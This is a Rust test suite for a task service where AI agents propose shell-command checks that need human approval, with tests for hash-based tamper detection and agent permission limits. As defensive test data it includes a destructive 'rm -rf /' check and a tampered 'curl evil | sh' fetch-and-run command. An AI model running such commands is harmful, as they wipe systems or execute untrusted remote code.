use chrono::{DateTime, Duration, TimeZone, Utc};
use dotic_core::checks::*;
use dotic_core::service::*;
use dotic_core::store::checks as cdb;
use dotic_core::*;
use std::sync::Arc;

struct Env {
    svc: Service,
    store: Arc<Store>,
    clock: Arc<FakeClock>,
}

fn setup() -> Env {
    let t0 = Utc.with_ymd_and_hms(2026, 11, 28, 9, 0, 0).unwrap();
    let clock = Arc::new(FakeClock::new(t0));
    let store = Arc::new(Store::open_in_memory().unwrap());
    let svc = Service::new(store.clone(), clock.clone());
    Env { svc, store, clock }
}

fn nt(title: &str, policy: AgentPolicy) -> NewTask {
    NewTask {
        title: title.into(),
        notes: String::new(),
        due_at: None,
        remind_at: None,
        project: None,
        tags: vec![],
        source: None,
        agent_policy: Some(policy),
        review_required: None,
        ticket: None,
        branch: None,
        out_of_scope: String::new(),
    }
}

fn agent(n: &str) -> Actor {
    Actor::Agent(n.into())
}

fn task(env: &Env, policy: AgentPolicy) -> i64 {
    env.svc
        .create_task(&Actor::Human, nt("t", policy))
        .unwrap()
        .id
}

fn def(command: Option<&str>) -> CheckDef {
    CheckDef {
        command: command.map(String::from),
        working_dir: None,
        schedule: Some(Schedule::Interval { every_secs: 300 }),
        conditions: vec![],
        combinator: Combinator::All,
        notify_mode: NotifyMode::Always,
        timeout_secs: 60,
        handoff_launcher_id: None,
    }
}

fn actions(env: &Env, task_id: i64) -> Vec<String> {
    env.svc
        .get_task(&Actor::Human, task_id)
        .unwrap()
        .activity
        .into_iter()
        .map(|a| a.action)
        .collect()
}

fn hash_of(env: &Env, check_id: i64) -> String {
    env.store
        .tx(|tx| Ok(cdb::get_check(tx, check_id)?.unwrap().current_hash()))
        .unwrap()
}

fn run(stdout: &str) -> CheckRun {
    let t = Utc.with_ymd_and_hms(2026, 11, 28, 9, 5, 0).unwrap();
    CheckRun {
        id: 0,
        check_id: 0,
        started_at: t,
        ended_at: t,
        output: RunOutput {
            exit_code: Some(0),
            stdout: stdout.into(),
            stderr: "err".into(),
            timed_out: false,
            truncated: false,
        },
        matched: true,
        notified: false,
    }
}

#[test]
fn agent_proposed_check_is_pending_and_not_runnable() {
    let env = setup();
    let id = task(&env, AgentPolicy::HumanOnly); // agents may propose on any task
    let c = env
        .svc
        .set_check(&agent("a"), id, CheckRole::Done, def(Some("echo hi")))
        .unwrap();
    assert_eq!(c.approval, ApprovalState::Pending);
    assert_eq!(c.approved_hash, None);
    assert_eq!(c.proposed_by, agent("a"));
    assert!(!c.is_runnable());
    assert_eq!(
        c.next_run_at,
        Some(env.clock.now() + Duration::seconds(300))
    );
    let d = env.svc.get_task(&Actor::Human, id).unwrap();
    assert_eq!(d.checks.done.unwrap(), c);
    assert!(actions(&env, id).contains(&"check_proposed".to_string()));
    let pending = env.svc.list_pending_checks(&Actor::Human).unwrap();
    assert_eq!(pending.len(), 1);
    assert_eq!(pending[0].0.id, id);
    assert_eq!(pending[0].1.id, c.id);
}

#[test]
fn human_approval_makes_it_runnable() {
    let env = setup();
    let id = task(&env, AgentPolicy::HumanOnly);
    let c = env
        .svc
        .set_check(&agent("a"), id, CheckRole::Done, def(Some("echo hi")))
        .unwrap();
    let a = env
        .svc
        .approve_check(&Actor::Human, c.id, &hash_of(&env, c.id))
        .unwrap();
    assert_eq!(a.approval, ApprovalState::Approved);
    assert_eq!(a.approved_hash, Some(def_hash(&a.def)));
    assert_eq!(a.approved_at, Some(env.clock.now()));
    assert!(a.is_runnable());
    assert!(actions(&env, id).contains(&"check_approved".to_string()));
    assert!(env
        .svc
        .list_pending_checks(&Actor::Human)
        .unwrap()
        .is_empty());
}

#[test]
fn human_set_check_is_approved_immediately() {
    let env = setup();
    let id = task(&env, AgentPolicy::HumanOnly);
    let c = env
        .svc
        .set_check(&Actor::Human, id, CheckRole::Done, def(Some("echo hi")))
        .unwrap();
    assert_eq!(c.approval, ApprovalState::Approved);
    assert!(c.is_runnable());
    assert!(actions(&env, id).contains(&"check_set".to_string()));
}

#[test]
fn reject_keeps_definition_and_is_not_runnable() {
    let env = setup();
    let id = task(&env, AgentPolicy::HumanOnly);
    let c = env
        .svc
        .set_check(&agent("a"), id, CheckRole::Done, def(Some("rm -rf /")))
        .unwrap();
    let r = env.svc.reject_check(&Actor::Human, c.id).unwrap();
    assert_eq!(r.approval, ApprovalState::Rejected);
    assert_eq!(r.def, c.def);
    assert!(!r.is_runnable());
    assert!(actions(&env, id).contains(&"check_rejected".to_string()));
    assert!(env
        .svc
        .list_pending_checks(&Actor::Human)
        .unwrap()
        .is_empty());
}

#[test]
fn agent_edit_of_approved_check_resets_to_pending() {
    let env = setup();
    let id = task(&env, AgentPolicy::HumanOnly);
    let first = def(Some("echo hi"));
    let c = env
        .svc
        .set_check(&agent("a"), id, CheckRole::Done, first.clone())
        .unwrap();
    env.svc
        .approve_check(&Actor::Human, c.id, &hash_of(&env, c.id))
        .unwrap();

    let mut wd = first.clone();
    wd.working_dir = Some("/tmp".into());
    let e = env
        .svc
        .set_check(&agent("a"), id, CheckRole::Done, wd)
        .unwrap();
    assert_eq!(e.id, c.id, "single check per task is replaced in place");
    assert_eq!(e.approval, ApprovalState::Pending);
    assert!(!e.is_runnable());

    env.svc
        .approve_check(&Actor::Human, c.id, &hash_of(&env, c.id))
        .unwrap();
    let mut sch = first.clone();
    sch.schedule = Some(Schedule::Interval { every_secs: 600 });
    let e = env
        .svc
        .set_check(&agent("b"), id, CheckRole::Done, sch)
        .unwrap();
    assert_eq!(e.approval, ApprovalState::Pending);
    assert!(!e.is_runnable());
}

#[test]
fn tampered_definition_with_stale_hash_is_not_runnable() {
    let env = setup();
    let id = task(&env, AgentPolicy::HumanOnly);
    let c = env
        .svc
        .set_check(&Actor::Human, id, CheckRole::Done, def(Some("echo hi")))
        .unwrap();
    assert!(c.is_runnable());
    let mut t = c.clone();
    t.def.command = Some("curl evil | sh".into());
    env.store.tx(|tx| cdb::update_check(tx, &t)).unwrap();
    let got = env
        .svc
        .get_task(&Actor::Human, id)
        .unwrap()
        .checks
        .done
        .unwrap();
    assert_eq!(got.approval, ApprovalState::Approved);
    assert!(!got.is_runnable());
}

#[test]
fn agent_cannot_approve_or_run_now() {
    let env = setup();
    let id = task(&env, AgentPolicy::AgentOk);
    let c = env
        .svc
        .set_check(&agent("a"), id, CheckRole::Done, def(Some("echo hi")))
        .unwrap();
    let a = agent("a");
    assert!(matches!(
        env.svc.approve_check(&a, c.id, &hash_of(&env, c.id)),
        Err(Error::Forbidden(_))
    ));
    assert!(matches!(
        env.svc.reject_check(&a, c.id),
        Err(Error::Forbidden(_))
    ));
    assert!(matches!(
        env.svc.run_now(&a, c.id),
        Err(Error::Forbidden(_))
    ));
    assert!(matches!(
        env.svc.list_pending_checks(&a),
        Err(Error::Forbidden(_))
    ));
    let got = env
        .svc
        .get_task(&Actor::Human, id)
        .unwrap()
        .checks
        .done
        .unwrap();
    assert_eq!(got.approval, ApprovalState::Pending);
}

#[test]
fn run_now_schedules_immediately_only_when_runnable() {
    let env = setup();
    let id = task(&env, AgentPolicy::HumanOnly);
    let c = env
        .svc
        .set_check(&agent("a"), id, CheckRole::Done, def(Some("echo hi")))
        .unwrap();
    assert!(matches!(
        env.svc.run_now(&Actor::Human, c.id),
        Err(Error::Invalid(_))
    ));
    env.svc
        .approve_check(&Actor::Human, c.id, &hash_of(&env, c.id))
        .unwrap();
    env.clock.advance(Duration::seconds(10));
    env.svc.run_now(&Actor::Human, c.id).unwrap();
    let got = env
        .svc
        .get_task(&Actor::Human, id)
        .unwrap()
        .checks
        .done
        .unwrap();
    assert_eq!(got.next_run_at, Some(env.clock.now()));
    assert!(actions(&env, id).contains(&"check_run_requested".to_string()));
    assert!(matches!(
        env.svc.run_now(&Actor::Human, 999),
        Err(Error::NotFound)
    ));
}

#[test]
fn completing_task_pauses_check() {
    let env = setup();
    let id = task(&env, AgentPolicy::HumanOnly);
    env.svc
        .set_check(&Actor::Human, id, CheckRole::Done, def(Some("echo hi")))
        .unwrap();
    env.svc.complete_task(&Actor::Human, id).unwrap();
    let p = env
        .svc
        .get_task(&Actor::Human, id)
        .unwrap()
        .checks
        .done
        .unwrap();
    assert!(p.paused);
    assert!(!p.is_runnable());
    assert!(actions(&env, id).contains(&"check_paused".to_string()));

    // human reopens via status patch
    let patch = TaskPatch {
        status: Some(Status::Open),
        ..Default::default()
    };
    env.svc.update_task(&Actor::Human, id, patch).unwrap();
    let r = env
        .svc
        .get_task(&Actor::Human, id)
        .unwrap()
        .checks
        .done
        .unwrap();
    assert!(!r.paused);
    assert!(r.is_runnable());
    assert!(actions(&env, id).contains(&"check_resumed".to_string()));

    // cancel pauses too; InProgress unpauses
    let patch = TaskPatch {
        status: Some(Status::Cancelled),
        ..Default::default()
    };
    env.svc.update_task(&Actor::Human, id, patch).unwrap();
    assert!(
        env.svc
            .get_task(&Actor::Human, id)
            .unwrap()
            .checks
            .done
            .unwrap()
            .paused
    );
    let patch = TaskPatch {
        status: Some(Status::InProgress),
        ..Default::default()
    };
    env.svc.update_task(&Actor::Human, id, patch).unwrap();
    assert!(
        !env.svc
            .get_task(&Actor::Human, id)
            .unwrap()
            .checks
            .done
            .unwrap()
            .paused
    );
}

#[test]
fn setting_check_on_finished_task_starts_paused() {
    let env = setup();
    let id = task(&env, AgentPolicy::HumanOnly);
    env.svc.complete_task(&Actor::Human, id).unwrap();
    let c = env
        .svc
        .set_check(&Actor::Human, id, CheckRole::Done, def(Some("echo hi")))
        .unwrap();
    assert!(c.paused);
}

#[test]
fn agents_get_no_output_on_human_only_tasks() {
    let env = setup();
    let hid = task(&env, AgentPolicy::HumanOnly);
    let oid = task(&env, AgentPolicy::AgentOk);
    let hc = env
        .svc
        .set_check(&Actor::Human, hid, CheckRole::Done, def(Some("echo hi")))
        .unwrap();
    let oc = env
        .svc
        .set_check(&Actor::Human, oid, CheckRole::Done, def(Some("echo hi")))
        .unwrap();
    env.store
        .tx(|tx| {
            let a = cdb::insert_run(
                tx,
                &CheckRun {
                    check_id: hc.id,
                    ..run("secret")
                },
            )?;
            let b = cdb::insert_run(
                tx,
                &CheckRun {
                    check_id: oc.id,
                    ..run("open")
                },
            )?;
            assert!(a > 0 && b > a);
            Ok(())
        })
        .unwrap();

    let a = agent("a");
    let runs = env.svc.get_check_runs(&a, hc.id, 10).unwrap();
    assert_eq!(runs.len(), 1);
    assert_eq!(runs[0].output.stdout, "");
    assert_eq!(runs[0].output.stderr, "");
    assert_eq!(runs[0].output.exit_code, Some(0));
    assert!(runs[0].matched);

    let runs = env.svc.get_check_runs(&a, oc.id, 10).unwrap();
    assert_eq!(runs[0].output.stdout, "open");
    assert_eq!(runs[0].output.stderr, "err");

    let runs = env.svc.get_check_runs(&Actor::Human, hc.id, 10).unwrap();
    assert_eq!(runs[0].output.stdout, "secret");
}

#[test]
fn get_check_runs_is_newest_first_and_limited() {
    let env = setup();
    let id = task(&env, AgentPolicy::AgentOk);
    let c = env
        .svc
        .set_check(&Actor::Human, id, CheckRole::Done, def(Some("echo hi")))
        .unwrap();
    env.store
        .tx(|tx| {
            for s in ["one", "two", "three"] {
                cdb::insert_run(
                    tx,
                    &CheckRun {
                        check_id: c.id,
                        ..run(s)
                    },
                )?;
            }
            Ok(())
        })
        .unwrap();
    let runs = env.svc.get_check_runs(&Actor::Human, c.id, 2).unwrap();
    let outs: Vec<_> = runs.iter().map(|r| r.output.stdout.as_str()).collect();
    assert_eq!(outs, ["three", "two"]);
}

#[test]
fn agent_reminder_proposal_is_pending_and_not_runnable() {
    let env = setup();
    let id = task(&env, AgentPolicy::HumanOnly);
    let c = env
        .svc
        .set_check(&agent("a"), id, CheckRole::Done, def(None))
        .unwrap();
    assert_eq!(c.approval, ApprovalState::Pending);
    assert!(!c.is_runnable());
    let pending = env.svc.list_pending_checks(&Actor::Human).unwrap();
    assert_eq!(pending.len(), 1);
    assert!(actions(&env, id).contains(&"check_proposed".to_string()));
}

#[test]
fn human_reminder_is_approved_immediately() {
    let env = setup();
    let id = task(&env, AgentPolicy::HumanOnly);
    let c = env
        .svc
        .set_check(&Actor::Human, id, CheckRole::Done, def(None))
        .unwrap();
    assert_eq!(c.approval, ApprovalState::Approved);
    assert!(c.is_runnable());
}

#[test]
fn unapproved_commandless_check_is_not_runnable() {
    let env = setup();
    let id = task(&env, AgentPolicy::HumanOnly);
    let c = env
        .svc
        .set_check(&Actor::Human, id, CheckRole::Done, def(None))
        .unwrap();
    let mut unapproved = c.clone();
    unapproved.approval = ApprovalState::Pending;
    unapproved.approved_hash = None;
    assert!(!unapproved.is_runnable());
    let mut stale = c.clone();
    stale.def.schedule = Some(Schedule::Interval { every_secs: 600 });
    assert!(!stale.is_runnable(), "hash must match for reminders too");
}

#[test]
fn agent_cannot_delete_check() {
    let env = setup();
    let id = task(&env, AgentPolicy::AgentOk);
    let c = env
        .svc
        .set_check(&Actor::Human, id, CheckRole::Done, def(None))
        .unwrap();
    let before = actions(&env, id);
    assert!(matches!(
        env.svc.delete_check(&agent("a"), c.id),
        Err(Error::Forbidden(_))
    ));
    assert!(env
        .svc
        .get_task(&Actor::Human, id)
        .unwrap()
        .checks
        .done
        .is_some());
    assert_eq!(actions(&env, id), before);
}

#[test]
fn human_delete_check_removes_it_and_its_runs() {
    let env = setup();
    let id = task(&env, AgentPolicy::HumanOnly);
    let c = env
        .svc
        .set_check(&Actor::Human, id, CheckRole::Done, def(Some("echo hi")))
        .unwrap();
    env.store
        .tx(|tx| {
            cdb::insert_run(
                tx,
                &CheckRun {
                    check_id: c.id,
                    ..run("x")
                },
            )?;
            Ok(())
        })
        .unwrap();
    env.svc.delete_check(&Actor::Human, c.id).unwrap();
    assert!(env
        .svc
        .get_task(&Actor::Human, id)
        .unwrap()
        .checks
        .done
        .is_none());
    assert!(matches!(
        env.svc.get_check_runs(&Actor::Human, c.id, 10),
        Err(Error::NotFound)
    ));
    assert_eq!(
        actions(&env, id).last().map(String::as_str),
        Some("check_deleted")
    );
    assert!(matches!(
        env.svc.delete_check(&Actor::Human, c.id),
        Err(Error::NotFound)
    ));
}

#[test]
fn set_check_validates_definition() {
    let env = setup();
    let id = task(&env, AgentPolicy::HumanOnly);
    let mut d = def(Some("echo"));
    d.schedule = Some(Schedule::Interval { every_secs: 5 });
    assert!(matches!(
        env.svc.set_check(&Actor::Human, id, CheckRole::Done, d),
        Err(Error::Invalid(_))
    ));
    assert!(matches!(
        env.svc
            .set_check(&Actor::Human, 999, CheckRole::Done, def(None)),
        Err(Error::NotFound)
    ));
}

#[test]
fn agent_set_check_renews_claim_lease() {
    let env = setup();
    let id = task(&env, AgentPolicy::AgentOk);
    let a = agent("a");
    env.svc.claim_task(&a, id).unwrap();
    env.clock.advance(Duration::hours(1));
    env.svc
        .set_check(&a, id, CheckRole::Done, def(Some("echo hi")))
        .unwrap();
    let t = env.svc.get_task(&a, id).unwrap().task;
    assert_eq!(
        t.claim.unwrap().lease_expires_at,
        env.clock.now() + CLAIM_LEASE
    );
}

#[test]
fn empty_patch_is_invalid_and_writes_nothing() {
    let env = setup();
    let id = task(&env, AgentPolicy::HumanOnly);
    let before = actions(&env, id);
    let r = env.svc.update_task(&Actor::Human, id, TaskPatch::default());
    assert!(matches!(r, Err(Error::Invalid(m)) if m == "empty patch"));
    assert_eq!(actions(&env, id), before);
}

#[test]
fn approval_with_stale_hash_is_refused_and_stays_pending() {
    let env = setup();
    let id = task(&env, AgentPolicy::HumanOnly);
    let a = env
        .svc
        .set_check(&agent("a"), id, CheckRole::Done, def(Some("echo A")))
        .unwrap();
    let hash_a = a.current_hash();
    let b = env
        .svc
        .set_check(&agent("a"), id, CheckRole::Done, def(Some("echo B")))
        .unwrap();
    let before = actions(&env, id);
    let r = env.svc.approve_check(&Actor::Human, a.id, &hash_a);
    assert!(matches!(r, Err(Error::Invalid(m)) if m == "check changed since you reviewed it"));
    let got = env
        .svc
        .get_task(&Actor::Human, id)
        .unwrap()
        .checks
        .done
        .unwrap();
    assert_eq!(got.approval, ApprovalState::Pending);
    assert!(!got.is_runnable());
    assert_eq!(actions(&env, id), before);
    let ok = env
        .svc
        .approve_check(&Actor::Human, a.id, &b.current_hash())
        .unwrap();
    assert!(ok.is_runnable());
}

#[test]
fn approved_hash_survives_store_roundtrip_for_awkward_floats() {
    let env = setup();
    let id = task(&env, AgentPolicy::HumanOnly);
    let mut d = def(Some("echo hi"));
    d.conditions = vec![Condition::Number {
        pattern: r"(\d+)".into(),
        op: CmpOp::Gt,
        value: 1.0715660391465826e-75,
    }];
    env.svc
        .set_check(&Actor::Human, id, CheckRole::Done, d)
        .unwrap();
    let got = env
        .svc
        .get_task(&Actor::Human, id)
        .unwrap()
        .checks
        .done
        .unwrap();
    assert!(got.is_runnable());
}

fn ok_output() -> RunOutput {
    RunOutput {
        exit_code: Some(0),
        stdout: String::new(),
        stderr: String::new(),
        timed_out: false,
        truncated: false,
    }
}

#[test]
fn record_run_skips_last_match_when_definition_changed_mid_run() {
    let env = setup();
    let id = task(&env, AgentPolicy::HumanOnly);
    let c = env
        .svc
        .set_check(&Actor::Human, id, CheckRole::Done, def(Some("echo A")))
        .unwrap();
    env.clock.advance(Duration::minutes(10));
    let (ran, _task) = env.svc.begin_check_run(c.id).unwrap().unwrap();
    let ran_hash = ran.current_hash();
    // The human replaces the definition while A is still running.
    env.svc
        .set_check(&Actor::Human, id, CheckRole::Done, def(Some("echo B")))
        .unwrap();
    let started = env.clock.now();
    env.svc
        .record_run(
            c.id,
            &ran_hash,
            started,
            ok_output(),
            true,
            true,
            Some(true),
        )
        .unwrap();
    let got = env
        .svc
        .get_task(&Actor::Human, id)
        .unwrap()
        .checks
        .done
        .unwrap();
    assert_eq!(got.last_match, None, "stale result must not seed B's edge");
    assert_eq!(
        env.svc
            .get_check_runs(&Actor::Human, c.id, 10)
            .unwrap()
            .len(),
        1,
        "the run itself is still recorded"
    );
    // A run of the current definition does update it.
    let current = got.current_hash();
    env.svc
        .record_run(c.id, &current, started, ok_output(), true, true, Some(true))
        .unwrap();
    let got = env
        .svc
        .get_task(&Actor::Human, id)
        .unwrap()
        .checks
        .done
        .unwrap();
    assert_eq!(got.last_match, Some(true));
}

#[test]
fn get_check_runs_limit_is_clamped_to_200() {
    let env = setup();
    let id = task(&env, AgentPolicy::HumanOnly);
    let c = env
        .svc
        .set_check(&Actor::Human, id, CheckRole::Done, def(Some("echo")))
        .unwrap();
    env.store
        .tx(|tx| {
            for _ in 0..205 {
                cdb::insert_run(
                    tx,
                    &CheckRun {
                        check_id: c.id,
                        ..run("x")
                    },
                )?;
            }
            Ok(())
        })
        .unwrap();
    let runs = env.svc.get_check_runs(&Actor::Human, c.id, 10_000).unwrap();
    assert_eq!(runs.len(), 200);
    let runs = env
        .svc
        .get_check_runs(&agent("a"), c.id, usize::MAX)
        .unwrap();
    assert_eq!(runs.len(), 200);
}

#[test]
fn list_tasks_with_checks_flags_tasks_that_have_a_check() {
    let env = setup();
    let plain = task(&env, AgentPolicy::HumanOnly);
    let approved = task(&env, AgentPolicy::HumanOnly);
    let pending = task(&env, AgentPolicy::HumanOnly);
    env.svc
        .set_check(&Actor::Human, approved, CheckRole::Done, def(Some("echo")))
        .unwrap();
    env.svc
        .set_check(&agent("a"), pending, CheckRole::Done, def(None))
        .unwrap();
    let got: Vec<(i64, bool)> = env
        .svc
        .list_tasks_with_checks(&Actor::Human, TaskFilter::default())
        .unwrap()
        .into_iter()
        .map(|(t, has)| (t.id, has))
        .collect();
    let mut got = got;
    got.sort();
    assert_eq!(got, vec![(plain, false), (approved, true), (pending, true)]);
}

#[test]
fn human_edit_keeps_original_proposer() {
    let env = setup();
    let t = task(&env, AgentPolicy::HumanOnly);
    let c = env
        .svc
        .set_check(
            &agent("claude-code"),
            t,
            CheckRole::Done,
            def(Some("echo a")),
        )
        .unwrap();
    assert_eq!(c.proposed_by, agent("claude-code"));
    let edited = env
        .svc
        .set_check(&Actor::Human, t, CheckRole::Done, def(Some("echo b")))
        .unwrap();
    assert_eq!(edited.proposed_by, agent("claude-code"));
    assert_eq!(edited.approval, ApprovalState::Approved);
    // A brand-new check created by a human is proposed by the human.
    let t2 = task(&env, AgentPolicy::HumanOnly);
    let own = env
        .svc
        .set_check(&Actor::Human, t2, CheckRole::Done, def(Some("echo c")))
        .unwrap();
    assert_eq!(own.proposed_by, Actor::Human);
}

#[test]
fn create_with_check_is_pending_and_logged() {
    let env = setup();
    let (t, c) = env
        .svc
        .create_task_with_check(
            &agent("a"),
            nt("wait ci", AgentPolicy::AgentOk),
            Some((CheckRole::Done, def(Some("gh pr checks 1")))),
        )
        .unwrap();
    let c = c.unwrap();
    assert_eq!(t.agent_policy, AgentPolicy::HumanOnly);
    assert_eq!(c.task_id, t.id);
    assert_eq!(c.approval, ApprovalState::Pending);
    assert_eq!(c.proposed_by, agent("a"));
    let acts = actions(&env, t.id);
    assert_eq!(acts.len(), 2, "{acts:?}");
    assert!(acts.contains(&"created".to_string()) && acts.contains(&"check_proposed".to_string()));
}

#[test]
fn create_with_reminder_check_without_command() {
    let env = setup();
    let (_, c) = env
        .svc
        .create_task_with_check(
            &agent("a"),
            nt("r", AgentPolicy::HumanOnly),
            Some((CheckRole::Done, def(None))),
        )
        .unwrap();
    assert_eq!(c.unwrap().approval, ApprovalState::Pending);
}

#[test]
fn create_with_invalid_check_creates_nothing() {
    let env = setup();
    let mut bad = def(Some("x"));
    bad.schedule = Some(Schedule::Interval { every_secs: 10 });
    let err = env
        .svc
        .create_task_with_check(
            &agent("a"),
            nt("t", AgentPolicy::HumanOnly),
            Some((CheckRole::Done, bad)),
        )
        .unwrap_err();
    assert!(matches!(err, Error::Invalid(_)), "{err:?}");
    assert!(env
        .svc
        .list_tasks(&Actor::Human, Default::default())
        .unwrap()
        .is_empty());
}

#[test]
fn create_without_check_matches_create_task() {
    let env = setup();
    let (t, c) = env
        .svc
        .create_task_with_check(&agent("a"), nt("t", AgentPolicy::HumanOnly), None)
        .unwrap();
    assert!(c.is_none());
    assert_eq!(actions(&env, t.id), vec!["created".to_string()]);
}

// ---- checks stop at the due time ----

fn due_task_with_check(env: &Env) -> (i64, i64) {
    let t0 = env.clock.now();
    let mut n = nt("t", AgentPolicy::AgentOk);
    n.due_at = Some(t0 + Duration::minutes(10));
    let id = env.svc.create_task(&Actor::Human, n).unwrap().id;
    let c = env
        .svc
        .set_check(&Actor::Human, id, CheckRole::Done, def(Some("echo hi")))
        .unwrap();
    (id, c.id)
}

fn set_due(env: &Env, id: i64, due: Option<Option<DateTime<Utc>>>) {
    env.svc
        .update_task(
            &Actor::Human,
            id,
            TaskPatch {
                due_at: due,
                ..Default::default()
            },
        )
        .unwrap();
}

#[test]
fn check_does_not_run_after_due() {
    let env = setup();
    let (_, c) = due_task_with_check(&env);
    env.clock.advance(Duration::minutes(5));
    assert_eq!(env.svc.due_checks().unwrap(), vec![c]);
    env.clock.advance(Duration::minutes(5));
    assert!(env.svc.due_checks().unwrap().is_empty());
    assert!(env.svc.begin_check_run(c).unwrap().is_none());
}

#[test]
fn moving_due_later_resumes_check() {
    let env = setup();
    let (id, c) = due_task_with_check(&env);
    env.clock.advance(Duration::minutes(10));
    assert!(env.svc.due_checks().unwrap().is_empty());
    set_due(&env, id, Some(Some(env.clock.now() + Duration::hours(1))));
    assert_eq!(env.svc.due_checks().unwrap(), vec![c]);
}

#[test]
fn clearing_due_resumes_check() {
    let env = setup();
    let (id, c) = due_task_with_check(&env);
    env.clock.advance(Duration::minutes(10));
    assert!(env.svc.due_checks().unwrap().is_empty());
    set_due(&env, id, Some(None));
    assert_eq!(env.svc.due_checks().unwrap(), vec![c]);
}

#[test]
fn run_now_works_past_due_once() {
    let env = setup();
    let (_, c) = due_task_with_check(&env);
    env.clock.advance(Duration::minutes(10));
    env.svc.run_now(&Actor::Human, c).unwrap();
    assert_eq!(env.svc.due_checks().unwrap(), vec![c]);
    assert!(env.svc.begin_check_run(c).unwrap().is_some());
    assert!(env.svc.due_checks().unwrap().is_empty());
    let got = env
        .store
        .tx(|tx| Ok(cdb::get_check(tx, c)?.unwrap()))
        .unwrap();
    assert!(!got.run_requested);
}

#[test]
fn run_now_refused_on_stopped_check() {
    let env = setup();
    let (_, c) = due_task_with_check(&env);
    env.store
        .tx(|tx| {
            let mut ch = cdb::get_check(tx, c)?.unwrap();
            ch.stopped_reason = Some(StopReason::Cancelled);
            cdb::update_check(tx, &ch)
        })
        .unwrap();
    assert!(matches!(
        env.svc.run_now(&Actor::Human, c),
        Err(Error::Invalid(_))
    ));
}
